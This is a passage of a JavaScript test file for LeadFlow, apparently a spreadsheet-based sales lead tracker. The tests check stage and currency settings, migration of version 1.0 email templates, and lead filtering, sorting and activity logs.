  assert.deepEqual(saved.settings.allStages, ['Lead', 'Demo', 'Contract', 'Closed Won', 'Closed Lost']);
  assert.deepEqual(saved.settings.stageProbabilities, [25, 50, 75]);
  assert.deepEqual([saved.settings.currencySymbol, saved.settings.senderName], ['£', 'Shop Sales']);
  assert.equal(rt.callFromClient('addLead', { firstName: 'Ana' }).lead.stage, 'Lead', 'new leads start in the first stage');
  assert.equal(rt.callFromClient('addLead', { firstName: 'Ben', stage: 'demo' }).lead.stage, 'Demo');
  assert.throws(() => rt.call('addLead', { firstName: 'Cy', stage: 'Qualified' }), /Unknown stage/);
  assert.throws(() => rt.call('saveLeadFlowSettings', { stages: 'Closed Won\nClosed Lost' }), /at least one open pipeline stage/);
  assert.throws(() => rt.call('saveLeadFlowSettings', { currency: 'XYZ' }), /listed currencies/);

  // Version 1.0 kept templates inside the settings: they move to the Email Templates sheet.
  const legacy = newRuntime();
  legacy.eval(`PropertiesService.getDocumentProperties().setProperty('LF_settings', JSON.stringify({ autoEmailEnabled: false, defaultStages: ['New', 'Qualified', 'Closed Won', 'Closed Lost'], stageEmails: { Qualified: { name: 'Old intro', subject: 'Hi {firstName}', body: 'Old body', delayHours: 12 } } }))`);
  const setup = legacy.callFromClient('getEmailSetup');
  assert.deepEqual(setup.templates.map(t => [t.stage, t.name, t.delayHours]), [['Qualified', 'Old intro', 12]]);
  assert.deepEqual(legacy.callFromClient('getLeadFlowSettings').stages, ['New', 'Qualified']);
  assert.equal(JSON.parse(legacy.state.properties.document.get('LF_settings')).stageEmails, undefined);
});

test('getLeads reads a v1.0 sheet as plain data, filters, and sorts by latest activity', () => {
  const rt = newRuntime();
  rt.call('addLead', ANA);
  rt.call('addLead', BEN);
  rt.call('addLead', { firstName: 'Cy', lastName: 'Tan', company: 'Initech', stage: 'Proposal', value: '700' });
  rt.call('updateLead', 'LEAD-0001', { notes: 'Called' });
  const all = rt.callFromClient('getLeads', {});
  assert.notEqual(all, null);
  assert.deepEqual(all.leads.map(l => l.id), ['LEAD-0001', 'LEAD-0003', 'LEAD-0002']);
  assert.deepEqual(rt.callFromClient('getLeads', { stage: 'qualified' }).leads.map(l => l.id), ['LEAD-0002']);
  assert.deepEqual(rt.callFromClient('getLeads', { search: 'INITECH' }).leads.map(l => l.id), ['LEAD-0003']);
  const recent = rt.callFromClient('getRecentActivities', 2).activities;
  assert.deepEqual(recent.map(a => [a.type, a.leadName]), [['Lead Updated', 'Ana Silva'], ['Lead Created', 'Cy Tan']]);
  assert.deepEqual(newRuntime().callFromClient('getRecentActivities', 5).activities, []);

  const foreign = newRuntime({ spreadsheet: { name: 'X', sheets: { Leads: [['Name', 'Phone'], ['Zed', '123']] } } });
  assert.throws(() => foreign.call('getLeads', {}), /does not look like a LeadFlow sheet/);
  assert.deepEqual(foreign.values('Leads'), [['Name', 'Phone'], ['Zed', 123]]);
});
